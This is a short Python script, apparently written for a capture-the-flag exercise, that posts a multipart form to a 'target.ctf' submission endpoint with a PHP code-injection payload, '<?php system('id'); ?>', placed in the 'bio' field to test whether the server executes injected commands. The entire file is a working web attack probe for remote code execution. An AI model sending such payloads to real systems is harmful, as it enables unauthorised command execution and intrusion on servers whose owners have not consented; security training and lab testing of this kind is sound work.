import requests

url = "http://target.ctf/submit"

multipart_text = {
    "username": (None, "admin"),
    "bio": (None, r"<?php system('id'); ?>")
}

response = requests.post(url, files=multipart_text)
print(response.text)